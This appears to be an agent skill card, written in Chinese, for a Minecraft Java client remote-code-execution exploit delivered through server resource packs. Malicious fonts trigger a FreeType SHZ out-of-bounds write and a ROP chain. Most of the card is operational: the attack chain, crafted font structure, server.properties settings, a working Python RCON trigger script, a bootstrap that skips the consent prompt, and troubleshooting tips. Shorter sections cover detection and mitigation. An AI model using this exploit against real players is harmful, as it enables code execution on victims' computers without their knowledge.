---
name: minecraft-resource-pack-rce
aliases: ["打MC客户端", "资源包字体能RCE", "minecraft服务器怎么打", "RCON逐face触发"]
description: Use when 打 Minecraft Java 客户端：服务器资源包字体→FreeType RCE。含 pack 结构、server.properties、RCON 逐 face 触发时序。
version: 1.0.0
revision_date: 2026-11-25
tags: [minecraft, minecraft2shell, 资源包, resource-pack, 字体, ttf, freetype, shz, 客户端rce, rce, rcon, 26.3, 1.20.5, 服务端投递]
---

# Minecraft Java 资源包字体 RCE（minecraft2shell）

**一句话**：服务器在 `server.properties` 里挂一个资源包，包里塞 144 个同构 TrueType 字体；客户端接受资源包后，服务端用 `title ... actionbar` 依次把每个 face 的 `F`、`A` 字形逼出来渲染，触发 FreeType `SHZ` 复合字形越界写（<= 2.14.3），劫持解释器回调走 ROP。Mojang 签名 26.3 Windows 客户端实测：计算器弹出、游戏进程退出。利用原理见 `freetype-shz-oob-write`。

## 0. 版本矩阵

| Minecraft | FreeType | 状态 |
|---|---|---|
| 1.21.4 及更早 | 不用 FreeType | 不受影响 |
| 1.20.5（24w03a）– 1.21.11 | 2.13.2 | 受影响 |
| 26.1.x / 26.2 | 2.14.1 | 受影响 |
| 26.3 | 2.14.3 | 首发受影响；2026-11-24 起官方换库，完全退出重启后修复 |
| 26.4-snapshot-10 | 2.14.3 | 受影响（截至 2026-11-25 报道） |

- Windows 是已 weaponized 的平台（PoC 的 RVA 全是 Win64）；漏洞本身跨平台，Linux/macOS 需要自己标定偏移与 gadget。
- 没有 Minecraft 专属 CVE；上游是 FreeType #1419/#1420、Project Zero 505355061，浏览器侧 CVE-2026-10701。
- 投递前提：客户端接受资源包。服务器首次会让玩家点确认；`servers.dat` 里该服务器 `acceptTextures=1`（曾信任过）时无提示直接应用。`require-resource-pack=true` 会踢掉拒绝的玩家。

## 1. 攻击链

1. 服务器广告资源包：`resource-pack=<url>`、`resource-pack-sha1=<大写SHA1>`、`resource-pack-id=<uuid>`、`require-resource-pack=true`。
2. 客户端下载 zip、校验 SHA-1、解到 pack 目录；`pack.mcmeta` 的 `min_format/max_format=97` 必须匹配客户端。
3. 包内有 144 个 `ctf:deferred-NNN` 字体，每个 JSON 都是 `space` provider（A/F/G advance 64.0）+ `ttf` provider。
4. 服务端经 RCON 发 `title <player> actionbar {"text":"F","font":"ctf:deferred-NNN"}`，强制 FontManager 构建该 face 并选中字形 F → `FT_Load_Glyph` 跑 hinting。
5. F 阶段（每 face 一次）：字形执行真实 `WS` 让 FreeType 分配 16,384 cell 的 `glyfStorage` 并清零；同时 SHZ 扫写打到 `ctx.error`，`+0x80` 后变成 `Invalid_Opcode`，FreeType 进入字体自带的 `IDEF 0x36` 恢复程序。
6. 全部 F 跑完、静默 15 s，进 A 阶段：`A` 的 IDEF 程序用 `WS` 把 94 个 ROP cell 写进持久存储，并用运行时读到的回调/栈指针拼 64-bit 地址；SHZ 再把 `zp2.cur` 打偏。
7. IDEF 结尾 `SCFS` 改解释器回调 → `FT_Load_Glyph` 收尾间接调用 → `pop rsp; ret` → VM 栈 `+0x7000` 的 ROP 链 → `GetModuleHandleExW`/`GetProcAddress("WinExec")` → `calc.exe` → `ExitProcess`。客户端退出。

## 2. 资源包结构（实测 289 项）

```
pack.mcmeta
assets/ctf/font/deferred-000.json ... deferred-143.json
assets/ctf/font/deferred-000.ttf  ... deferred-143.ttf
```

`pack.mcmeta`：

```json
{"pack":{"description":"Deferred C104 144-face self-adjacent pulse","min_format":97,"max_format":97}}
```

每个字体 JSON：

```json
{"providers":[
  {"type":"space","advances":{"A":64.0,"F":64.0,"G":64.0}},
  {"type":"ttf","file":"ctf:deferred-000.ttf","shift":[0.0,0.0],"size":1.0,"oversample":1.0}
]}
```

作用：`space` provider 让 A/F/G 的排版宽度变成 64，actionbar 选字时不会命中空格字形，从而落到 `ttf` provider；`@` 未在 advances 里，保留为未遮罩字形，用于字体 reload 时"养"住 TTF。

TTF 内部（144 个文件只有 `head`/`name` 不同，`fpgm` 完全一致，md5 `b75360d21e068bdc73714cb779df19e0`）：

| 表/字段 | 值 |
|---|---|
| `fpgm` | 10,426 B；2,100 条指令：86 `WS`、85 `GC`、8 `SCFS`、8 `SHPIX`、1 `IDEF`（绑定 `0x36`） |
| `maxp` | numGlyphs 9，maxPoints 100，maxCompPoints 66，maxStorage 16384，maxStackElements 8192，maxSizeInstr 10426，maxCompDepth 3，maxInstructionDefs 1 |
| `cmap` | F→glyph 7，G→glyph 8（@ 走 .notdef） |
| `prep` | `b1 04 03 8e`（INSTCTRL） |
| glyph 0 | 4 点，48×64 |
| glyph 1 | 100 真实点，297×80 —— 不被任何复合引用，只负责把 `maxp.maxPoints` 撑到 100，从而让 zone 分配 104 点 |
| glyph 2 | 1 点，零尺寸 |
| glyph 3 | 64 点，189×80 |
| glyph 4 | 复合 1 个组件 → glyph 2；51 B 指令：`SVTCA` + 7×`DUP/ADD` + `SCFS` + `SHZ(zone=1)` ×2 |
| glyph 5 | 复合 2 个组件 → glyph 2 + glyph 4；1 B 指令（`SVTCA[1]`） |
| glyph 6 | 复合 2 个组件 → glyph 3 + glyph 5；无指令 |
| glyph 7/8 | 4 点、1024×1024 空壳，供 F/G 映射 |

加载 glyph 6 时依次拼出 zone：glyph 3 的 64 点 + glyph 5 第一组件 glyph 2 的 1 点 → 进到 glyph 4 时 `start_point=65`，`cur = P + 0x208`；`maxPoints=100` 让整块点缓冲按 104 点（含 4 phantom）分配，SHZ 的 66 个表观点就从 `P+0x208` 一路扫到 `P+0x410`。

## 3. 服务端配置

`server.properties` 关键行（PoC 原文）：

```properties
server-ip=127.0.0.1
server-port=25565
online-mode=false
enforce-secure-profile=false
white-list=false
level-type=minecraft:flat
difficulty=peaceful
spawn-monsters=false
enable-rcon=true
rcon.port=25575
rcon.password=<随机>
broadcast-rcon-to-ops=false
resource-pack=http://127.0.0.1:8766/resource-pack.zip
resource-pack-sha1=<zip 的 SHA-1，大写>
resource-pack-id=<uuid>
require-resource-pack=true
```

`resource-pack-sha1` 与 zip 字节必须一致，否则客户端拒包，后面全不触发。HTTP 服务只要能把 zip 发出去即可（PoC 用 `http.server`）。

## 4. 触发：RCON 逐 face 打 actionbar

RCON 协议：包长(4, LE) + 请求 id(4) + 类型(4) + body + `\x00\x00`；类型 3 认证，类型 2 执行命令。每条命令用递增 id，读回同 id 的响应。

```python
import socket, struct, json, time
def pkt(rid, typ, text):
    body = text.encode() + b"\x00\x00"
    return struct.pack("<iii", 4 + 4 + len(body), rid, typ) + body

s = socket.create_connection(("127.0.0.1", 25575), timeout=10)
s.sendall(pkt(1, 3, RCON_PASSWORD))
time.sleep(0.2); s.recv(4096)

rid = 1
for ch, delay in (("F", 0.65), ("A", 1.2)):
    for face in range(144):
        rid += 1
        body = json.dumps({"text": ch, "font": f"ctf:deferred-{face:03d}"}, separators=(",", ":"))
        s.sendall(pkt(rid, 2, f"title ProofClient actionbar {body}"))
        resp = s.recv(65535)
        assert b"Showing new actionbar" in resp, resp
        time.sleep(delay)
    time.sleep(15)   # 阶段间静默，让上一轮状态落定
```

时序：F 阶段 144 face × 0.65 s ≈ 94 s；静默 15 s；A 阶段 144 × 1.2 s ≈ 173 s（客户端退出即停）。PoC 用固定顺序，不做地址扫描、不做 face 选择。

## 5. 实验环境（bootstrap）

`bootstrap.py` 从 Mojang 官方元数据拉全套：

- `version_manifest_v2.json` → 26.3 的 `client.jar`、`server.jar`、libraries（含 `natives-windows` 里的 `freetype.dll`）、logging 配置；
- asset index 与 objects（`resources.download.minecraft.net`）；
- Mojang Java 25.0.1 runtime（`java-runtime-epsilon`，校验 `java -version`）；
- 写 `options.txt`：`version:5023`、空资源包列表；
- 写 `servers.dat`：本地服务器条目带 `acceptTextures=1`（NBT byte），实现无提示接受资源包；
- 生成 `classpath.txt` 与 `manifest.json`，用 `net.minecraft.client.main.Main --username ProofClient --version 26.3 ...` 启动原版客户端。

这套只用于授权测试环境；对真实玩家投递要靠服务器资源包 + 玩家接受。

## 6. 成功判据

- 终端逐 face 打印 `accepted`，`PHASE_F COMPLETE 144/144`、`PHASE_A COMPLETE 144/144`；
- 出现新的 `calc.exe` / `CalculatorApp.exe` 进程（PoC 用 Toolhelp32 快照比对基线），窗口可见；
- Minecraft 客户端进程退出（ROP 尾部 `ExitProcess`）；
- `runs/` 下有结果文件。

没有计算器时按顺序查：`natives/freetype.dll` 版本是否 2.14.3 → 资源包是否真的被应用（日志/sha1）→ actionbar 命令是否 `Showing new actionbar` → face 是否被 build（字体名拼写）→ 时序是否太密（堆未落位）。

## 7. 检测（蓝队）

资源包侧（用 `freetype-shz-oob-write/scripts/scan_ttf.py --pack`）：

- 任何 TTF `fpgm` > 2 KB、含 `IDEF`、`maxStorage>0`、`maxStackElements>4096`；
- 复合字形指令里出现 `0x36`（SHZ）；
- 大量等长、仅 `name/head` 不同的 TTF（同一 `fpgm` md5 重复几十次）；
- `space` provider 把 A/F/G advance 设成异常大值 + 紧跟 `ttf` provider。

客户端侧：

- `natives/freetype.dll` 文件版本 < 2.15.0；
- 崩溃栈 `Move_Zp2_Point` / `Ins_SHZ` / `ttinterp.c`，或 `hs_err_pid*.log` 指向字体加载线程；
- 游戏进程无退出码消失且伴随计算器/命令行等子进程。

服务端侧：

- 短时间大量 `title ... actionbar` 且 JSON 里带 `font:"<namespace>:..."`（144 次/90 秒量级）；
- `resource-pack` 指向陌生主机、`resource-pack-sha1` 频繁更换；
- RCON 来源不是运维网段。

## 8. 缓解

- 升级 FreeType 到 2.15.0；Minecraft 26.3 用户完全退出并由启动器更新后再进游戏。
- 1.20.5–26.2：把服务器的 **Server Resource Packs** 设为 Disabled，或客户端用 ResourceSpoofer 之类"假装接受、不下载"；不要点陌生服务器的资源包确认。
- 服务端：资源包白名单、审计新包、限制 RCON 暴露面。
- 企业终端：禁用未信任字体加载（Windows `DisableUntrustedFonts`），对游戏/渲染进程做子进程与崩溃监控。

## 9. 坑

- **同意关**：PoC 不绕过资源包确认；只有 `acceptTextures=1` 的可信服务器才无提示。别把"无提示"当成漏洞的一部分。
- **Windows-only 链**：RVA 绑死 26.3 的 `freetype.dll`；Linux/macOS 的 Minecraft 加载各自 native，需要重标定。
- **face 必须真的被渲染**：只装包不触发；actionbar 的 `text` 必须是 F/A（cmap 里有映射），`font` 必须精确命中 `ctf:deferred-NNN`。
- **144 个 face 是概率**：堆落位不对就崩或无事发生；重试/加 face 数，别指望一次必中。
- **pack format**：97 只对相应客户端版本有效；版本不匹配会提示"不兼容"并拒绝加载。
- **sha1**：大写十六进制，对 zip 原始字节；改一个字节都要重算。
- **别在生产服跑**：链尾是 `ExitProcess`，客户端必退；计算器只是信号。
- 修复状态会变：26.3 已换库，但 26.4 快照和旧版仍可能带 2.14.3，打之前先看 `freetype.dll` 版本。

## 10. 参考

- `references/pack-anatomy.md` — 144 face 包逐表实测数据、fpgm 指令统计、glyph 结构
- `freetype-shz-oob-write` 卡 — 根因、补丁差分、原语表、检测脚本
- 本机语料：`/root/TGSEC-Qtzuu/domains/0day-exploits/_auto-poc/minecraft2shell/`（README、poc.py、bootstrap.py、resource-pack.zip）
